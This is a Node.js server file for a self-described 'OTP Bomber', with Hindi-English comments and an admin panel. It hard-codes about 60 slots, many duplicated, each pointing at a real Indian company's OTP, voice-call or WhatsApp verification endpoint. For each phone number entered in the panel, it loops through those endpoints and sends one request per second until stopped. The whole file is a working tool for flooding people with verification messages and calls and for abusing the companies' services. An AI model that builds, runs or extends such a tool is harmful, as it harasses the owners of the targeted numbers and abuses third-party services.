// ============================================================
// api_server.js - Queue System + 60 API Slots + ADMIN PANEL
// Multiple numbers, 1 API call/sec per number, manual STOP
// ============================================================

const express = require('express');
const axios = require('axios');
const cors = require('cors');

const app = express();
app.use(cors());
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true, limit: '10mb' }));

// ============================================================
// ===== 60 API SLOTS (SEEDHA LINE-BY-LINE) =====
// ============================================================
const APIS_60_SLOTS = [
    { name: "Swiggy_Verified", method: "POST", url: "https://profile.swiggy.com/api/v3/app/request_call_verification", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone }) },
    { name: "SmartCoin_SMS", method: "POST", url: "https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone, channel: "SMS" }) },
    { name: "DamieCloud_SMS", method: "GET", url: "https://damiecloud.online/send/{phone}", headers: { "Accept": "*/*" } },
    { name: "TataCapital_Voice", method: "POST", url: "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "Redcliffe_WA", method: "POST", url: "https://api.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=false", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "Xylem_WA", method: "POST", url: "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone, countryCode: "+91" }) },
    { name: "CityMallWeb_WA", method: "POST", url: "https://citymall.live/web-api/auth/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "RL_1mg_SMS", method: "POST", url: "https://www.1mg.com/auth_api/v6/create_token", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ number: phone }) },
    { name: "Snapdeal", method: "POST", url: "https://m.snapdeal.com/signupCompleteAjax", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "j_mobilenumber={phone}" } },
    { name: "Flipkart_1", method: "POST", url: "https://1.rome.api.flipkart.com/1/action/view", headers: { "Content-Type": "application/json" }, data: { actionRequestContext: { loginId: "{phone}" } } },
    { name: "Vedantu", method: "POST", url: "https://user.vedantu.com/user/preLoginVerification", headers: { "Content-Type": "application/json" }, data: { phoneNumber: "{phone}" } },
    { name: "Khatabook", method: "POST", url: "https://api.khatabook.com/v1/auth/request-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "JioSaavn", method: "POST", url: "https://api1.jiosaavn.com/jio/sendOtp?__call=jio%2FsendOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: "+91" + phone }) },
    { name: "Tata Capital Business", method: "POST", url: "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobileNumber: phone }) },
    { name: "Swiggy_Verified", method: "POST", url: "https://profile.swiggy.com/api/v3/app/request_call_verification", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone }) },
    { name: "TataCapital_Retail", method: "POST", url: "https://retailonline.tatacapital.com/web/api/shaft/nli-otp/shaft-generate-otp/partner", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ body: { mobileNumber: phone } }) },
    { name: "UdyogPlus", method: "POST", url: "https://udyogplus.adityabirlacapital.com/api/msme/Form/GenerateOTP", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "MobileNumber={phone}" } },
    { name: "CityMall_Web", method: "POST", url: "https://citymall.live/web-api/auth/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "Cosmofeed", method: "POST", url: "https://prod.api.cosmofeed.com/api/user/authenticate", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phoneNumber: phone }) },
    { name: "Sephora", method: "POST", url: "https://sephora.in/api/service/application/user/authentication/v1.0/login/otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone }) },
    { name: "RealEstateIndia_Call", method: "POST", url: "https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "mob_num={phone}" } },
    { name: "BlinkrLoan", method: "POST", url: "https://backend.blinkrloan.com/api/user/v3/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "HeroFinCorp_WA", method: "POST", url: "https://loans.apps.herofincorp.com/api/generateOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "NoBroker_Verified", method: "POST", url: "https://www.nobroker.in/api/v3/account/otp/send", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "phone={phone}" } },
    { name: "SmartCoin_SMS", method: "POST", url: "https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone, channel: "SMS" }) },
    { name: "DamieCloud_SMS", method: "GET", url: "https://damiecloud.online/send/{phone}", headers: { "Accept": "*/*" } },
    { name: "TataCapital_Voice", method: "POST", url: "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "Redcliffe_WA", method: "POST", url: "https://api.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=false", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "Xylem_WA", method: "POST", url: "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone, countryCode: "+91" }) },
    { name: "CityMallWeb_WA", method: "POST", url: "https://citymall.live/web-api/auth/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "RL_1mg_SMS", method: "POST", url: "https://www.1mg.com/auth_api/v6/create_token", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ number: phone }) },
    { name: "Snapdeal", method: "POST", url: "https://m.snapdeal.com/signupCompleteAjax", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "j_mobilenumber={phone}" } },
    { name: "Flipkart_1", method: "POST", url: "https://1.rome.api.flipkart.com/1/action/view", headers: { "Content-Type": "application/json" }, data: { actionRequestContext: { loginId: "{phone}" } } },
    { name: "Vedantu", method: "POST", url: "https://user.vedantu.com/user/preLoginVerification", headers: { "Content-Type": "application/json" }, data: { phoneNumber: "{phone}" } },
    { name: "Khatabook", method: "POST", url: "https://api.khatabook.com/v1/auth/request-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "JioSaavn", method: "POST", url: "https://api1.jiosaavn.com/jio/sendOtp?__call=jio%2FsendOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: "+91" + phone }) },
    { name: "Tata Capital Business", method: "POST", url: "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobileNumber: phone }) },
    { name: "TataCapital_Retail", method: "POST", url: "https://retailonline.tatacapital.com/web/api/shaft/nli-otp/shaft-generate-otp/partner", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ body: { mobileNumber: phone } }) },
    { name: "UdyogPlus", method: "POST", url: "https://udyogplus.adityabirlacapital.com/api/msme/Form/GenerateOTP", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "MobileNumber={phone}" } },
    { name: "CityMall_Web", method: "POST", url: "https://citymall.live/web-api/auth/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "Cosmofeed", method: "POST", url: "https://prod.api.cosmofeed.com/api/user/authenticate", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phoneNumber: phone }) },
    { name: "Sephora", method: "POST", url: "https://sephora.in/api/service/application/user/authentication/v1.0/login/otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone }) },
    { name: "RealEstateIndia_Call", method: "POST", url: "https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "mob_num={phone}" } },
    { name: "BlinkrLoan", method: "POST", url: "https://backend.blinkrloan.com/api/user/v3/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "Swiggy_Verified", method: "POST", url: "https://profile.swiggy.com/api/v3/app/request_call_verification", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone }) },
    { name: "HeroFinCorp_WA", method: "POST", url: "https://loans.apps.herofincorp.com/api/generateOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "NoBroker_Verified", method: "POST", url: "https://www.nobroker.in/api/v3/account/otp/send", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "phone={phone}" } },
    { name: "SmartCoin_SMS", method: "POST", url: "https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone, channel: "SMS" }) },
    { name: "DamieCloud_SMS", method: "GET", url: "https://damiecloud.online/send/{phone}", headers: { "Accept": "*/*" } },
    { name: "TataCapital_Voice", method: "POST", url: "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone: phone }) },
    { name: "Redcliffe_WA", method: "POST", url: "https://api.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=false", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "CityMallWeb_WA", method: "POST", url: "https://citymall.live/web-api/auth/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "RL_1mg_SMS", method: "POST", url: "https://www.1mg.com/auth_api/v6/create_token", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ number: phone }) },
    { name: "Flipkart_1", method: "POST", url: "https://1.rome.api.flipkart.com/1/action/view", headers: { "Content-Type": "application/json" }, data: { actionRequestContext: { loginId: "{phone}" } } },
    { name: "Vedantu", method: "POST", url: "https://user.vedantu.com/user/preLoginVerification", headers: { "Content-Type": "application/json" }, data: { phoneNumber: "{phone}" } },
    { name: "JioSaavn", method: "POST", url: "https://api1.jiosaavn.com/jio/sendOtp?__call=jio%2FsendOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: "+91" + phone }) },
    { name: "Tata Capital Business", method: "POST", url: "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobileNumber: phone }) },
    { name: "UdyogPlus", method: "POST", url: "https://udyogplus.adityabirlacapital.com/api/msme/Form/GenerateOTP", headers: { "Content-Type": "application/x-www-form-urlencoded" }, data: { "_raw": "MobileNumber={phone}" } },
    { name: "CityMall_Web", method: "POST", url: "https://citymall.live/web-api/auth/send-otp", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ phone_number: phone }) },
    { name: "Swiggy_Verified", method: "POST", url: "https://profile.swiggy.com/api/v3/app/request_call_verification", headers: { "Content-Type": "application/json" }, data: (phone) => JSON.stringify({ mobile: phone }) }
];

// ============================================================
// ===== GLOBAL STATE =====
// ============================================================
let isSystemRunning = false;   // Manual STOP ke liye
let activeNumbers = [];        // [{ phone, slotIndex, success, failed, calls }]
let globalStats = { totalCalls: 0, totalSuccess: 0, totalFailed: 0 };
let perNumberTimers = {};      // phone -> setInterval id

// ============================================================
// ===== API CALL HELPER =====
// ============================================================
async function makeApiCall(api, phone) {
    try {
        let url = api.url;
        if (url.includes('{phone}')) url = url.replace(/{phone}/g, phone);

        const headers = { ...api.headers };
        delete headers['content-length'];
        delete headers['host'];

        let data = null;
        if (api.data) {
            if (typeof api.data === 'function') data = api.data(phone);
            else if (api.data._raw) data = api.data._raw.replace(/{phone}/g, phone);
            else data = JSON.stringify(api.data).replace(/{phone}/g, phone);
        }

        const config = { method: api.method, url, headers, timeout: 5000, validateStatus: () => true };

        if (api.method === 'POST' || api.method === 'PUT') {
            if (typeof data === 'string') {
                config.data = data;
                if (data.includes('=') && !data.startsWith('{')) headers['Content-Type'] = 'application/x-www-form-urlencoded';
            } else if (data) {
                config.data = JSON.stringify(data);
                if (!headers['Content-Type']) headers['Content-Type'] = 'application/json';
            }
        }

        const response = await axios(config);
        return { success: response.status >= 200 && response.status < 300, status: response.status };
    } catch (err) {
        return { success: false, status: null };
    }
}

// ============================================================
// ===== PER-NUMBER LOOP: 1 API CALL PER SECOND =====
// ============================================================
function startNumberLoop(entry) {
    const { phone } = entry;

    // Har second ek API call (slot index rotate hota rahega)
    const timer = setInterval(async () => {
        if (!isSystemRunning) {
            clearInterval(timer);
            return;
        }

        const api = APIS_60_SLOTS[entry.slotIndex % APIS_60_SLOTS.length];
        entry.slotIndex++;

        const result = await makeApiCall(api, phone);

        entry.calls++;
        if (result.success) { entry.success++; globalStats.totalSuccess++; }
        else { entry.failed++; globalStats.totalFailed++; }
        globalStats.totalCalls++;

    }, 1000);

    perNumberTimers[phone] = timer;
}

// ============================================================
// ===== ROUTES =====
// ============================================================
app.get('/', (req, res) => {
    res.json({
        status: 'ok',
        total_slots: APIS_60_SLOTS.length,
        running: isSystemRunning,
        active_numbers: activeNumbers.length,
        stats: globalStats
    });
});

// ---------- ADMIN PANEL ----------
app.get('/admin', (req, res) => {
    res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Admin Panel - OTP Bomber</title>
<style>
  * { box-sizing: border-box; }
  body { margin:0; font-family: system-ui, sans-serif; background:#0f172a; color:#e2e8f0; padding:16px; }
  h1 { font-size:20px; margin:0 0 16px; color:#38bdf8; }
  .card { background:#1e293b; border-radius:12px; padding:16px; margin-bottom:16px; }
  textarea { width:100%; height:120px; background:#0f172a; color:#e2e8f0; border:1px solid #334155; border-radius:8px; padding:10px; font-family:monospace; font-size:14px; }
  button { border:none; border-radius:8px; padding:12px 18px; font-size:15px; font-weight:600; cursor:pointer; margin-right:8px; margin-top:10px; }
  .btn-start { background:#22c55e; color:#052e16; }
  .btn-stop { background:#ef4444; color:#fff; }
  .btn-clear { background:#64748b; color:#fff; }
  button:disabled { opacity:.5; cursor:not-allowed; }
  .status { display:flex; gap:12px; flex-wrap:wrap; margin-top:10px; }
  .stat { background:#0f172a; border-radius:8px; padding:10px 14px; flex:1; min-width:120px; }
  .stat .label { font-size:11px; color:#94a3b8; text-transform:uppercase; }
  .stat .value { font-size:20px; font-weight:700; color:#38bdf8; }
  table { width:100%; border-collapse:collapse; font-size:13px; }
  th, td { padding:8px; text-align:left; border-bottom:1px solid #334155; }
  th { color:#94a3b8; font-size:11px; text-transform:uppercase; }
  .ok { color:#22c55e; } .fail { color:#ef4444; }
  .dot { display:inline-block; width:8px; height:8px; border-radius:50%; background:#22c55e; margin-right:6px; animation:pulse 1s infinite; }
  @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:.3} }
  #msg { margin-top:10px; font-size:13px; color:#fbbf24; }
</style>
</head>
<body>
<h1>🛡️ Admin Panel — Multi Number Bomber</h1>

<div class="card">
  <div style="font-size:13px;color:#94a3b8;margin-bottom:8px;">
    Numbers daalo (ek per line, 10 digit). Har number pe <b>1 API call / second</b> chalegi line-by-line jab tak STOP na karo.
  </div>
  <textarea id="numbers" placeholder="9876543210&#10;9123456789&#10;..."></textarea>
  <div>
    <button class="btn-start" id="startBtn" onclick="start()">▶ START</button>
    <button class="btn-stop" id="stopBtn" onclick="stop()" disabled>■ STOP</button>
    <button class="btn-clear" onclick="clearAll()">🗑 CLEAR</button>
  </div>
  <div id="msg"></div>
</div>

<div class="card">
  <div class="status">
    <div class="stat"><div class="label">Status</div><div class="value" id="sRunning">OFF</div></div>
    <div class="stat"><div class="label">Active Numbers</div><div class="value" id="sActive">0</div></div>
    <div class="stat"><div class="label">Total Calls</div><div class="value" id="sCalls">0</div></div>
    <div class="stat"><div class="label">Success</div><div class="value ok" id="sOk">0</div></div>
    <div class="stat"><div class="label">Failed</div><div class="value fail" id="sFail">0</div></div>
  </div>
</div>

<div class="card">
  <table>
    <thead><tr><th>Number</th><th>Calls</th><th>OK</th><th>Fail</th></tr></thead>
    <tbody id="tbody"></tbody>
  </table>
</div>

<script>
async function api(path, opts) {
  const r = await fetch(path, opts);
  return r.json();
}
function setMsg(t){ document.getElementById('msg').textContent = t; }

async function start() {
  const raw = document.getElementById('numbers').value;
  const numbers = raw.split(/[\\s,]+/).map(s=>s.trim()).filter(s=>/^\\d{10}$/.test(s));
  if (!numbers.length) { setMsg('❌ Koi valid 10-digit number nahi mila.'); return; }
  document.getElementById('startBtn').disabled = true;
  document.getElementById('stopBtn').disabled = false;
  setMsg('▶ Starting...');
  const res = await api('/admin/start', {
    method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({ numbers })
  });
  if (res.error) { setMsg('❌ ' + res.error); document.getElementById('startBtn').disabled=false; document.getElementById('stopBtn').disabled=true; return; }
  setMsg('✅ Running on ' + res.active + ' numbers');
}

async function stop() {
  setMsg('⏹ Stopping...');
  const res = await api('/admin/stop', { method:'POST' });
  document.getElementById('startBtn').disabled = false;
  document.getElementById('stopBtn').disabled = true;
  setMsg('⏹ Stopped. Total calls: ' + (res.stats.totalCalls||0));
}

async function clearAll() {
  document.getElementById('numbers').value = '';
  document.getElementById('tbody').innerHTML = '';
  setMsg('');
}

async function refresh() {
  try {
    const s = await api('/admin/status');
    document.getElementById('sRunning').textContent = s.running ? 'ON' : 'OFF';
    document.getElementById('sActive').textContent = s.active_numbers;
    document.getElementById('sCalls').textContent = s.stats.totalCalls;
    document.getElementById('sOk').textContent = s.stats.totalSuccess;
    document.getElementById('sFail').textContent = s.stats.totalFailed;
    const tbody = document.getElementById('tbody');
    tbody.innerHTML = s.numbers.map(n =>
      '<tr><td>' + (s.running ? '<span class="dot"></span>' : '') + n.phone + '</td>' +
      '<td>' + n.calls + '</td>' +
      '<td class="ok">' + n.success + '</td>' +
      '<td class="fail">' + n.failed + '</td></tr>'
    ).join('');
    document.getElementById('startBtn').disabled = s.running;
    document.getElementById('stopBtn').disabled = !s.running;
  } catch(e){}
}
setInterval(refresh, 1500);
refresh();
</script>
</body>
</html>`);
});

// ---------- ADMIN APIs ----------
app.post('/admin/start', (req, res) => {
    const { numbers } = req.body;
    if (!Array.isArray(numbers) || numbers.length === 0)
        return res.status(400).json({ error: 'No numbers provided.' });

    // Agar already chal raha hai, pehle stop karo
    if (isSystemRunning) stopSystem();

    activeNumbers = numbers.map(p => ({
        phone: p,
        slotIndex: 0,
        calls: 0,
        success: 0,
        failed: 0
    }));
    globalStats = { totalCalls: 0, totalSuccess: 0, totalFailed: 0 };
    isSystemRunning = true;

    // Har number ke liye independent 1-sec loop start karo
    // (Matlab har number pe per second 1 API call, line-by-line)
    activeNumbers.forEach(entry => startNumberLoop(entry));

    console.log(`▶️ ADMIN START: ${numbers.length} numbers active`);
    res.json({ success: true, active: numbers.length });
});

app.post('/admin/stop', (req, res) => {
    stopSystem();
    res.json({ success: true, stats: globalStats });
});

app.get('/admin/status', (req, res) => {
    res.json({
        running: isSystemRunning,
        active_numbers: activeNumbers.length,
        stats: globalStats,
        numbers: activeNumbers.map(n => ({
            phone: n.phone,
            calls: n.calls,
            success: n.success,
            failed: n.failed
        }))
    });
});

// ---------- STOP HELPER ----------
function stopSystem() {
    isSystemRunning = false;
    Object.values(perNumberTimers).forEach(t => clearInterval(t));
    perNumberTimers = {};
    activeNumbers = activeNumbers.map(n => ({
        phone: n.phone,
        slotIndex: n.slotIndex,
        calls: n.calls,
        success: n.success,
        failed: n.failed
    }));
    console.log(`⏹ ADMIN STOP: ${activeNumbers.length} numbers stopped | Calls: ${globalStats.totalCalls}`);
}

// ---------- PURANA /bomb route (backward compat) ----------
app.post('/bomb', async (req, res) => {
    const { phone } = req.body;
    if (!phone || phone.length !== 10) return res.status(400).json({ error: 'Invalid phone number.' });
    res.json({ success: true, message: 'Use /admin panel for continuous control.' });
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 API Server running on port ${PORT}`);
    console.log(`📊 Slots: ${APIS_60_SLOTS.length}`);
    console.log(`👑 Admin Panel: http://localhost:${PORT}/admin`);
});
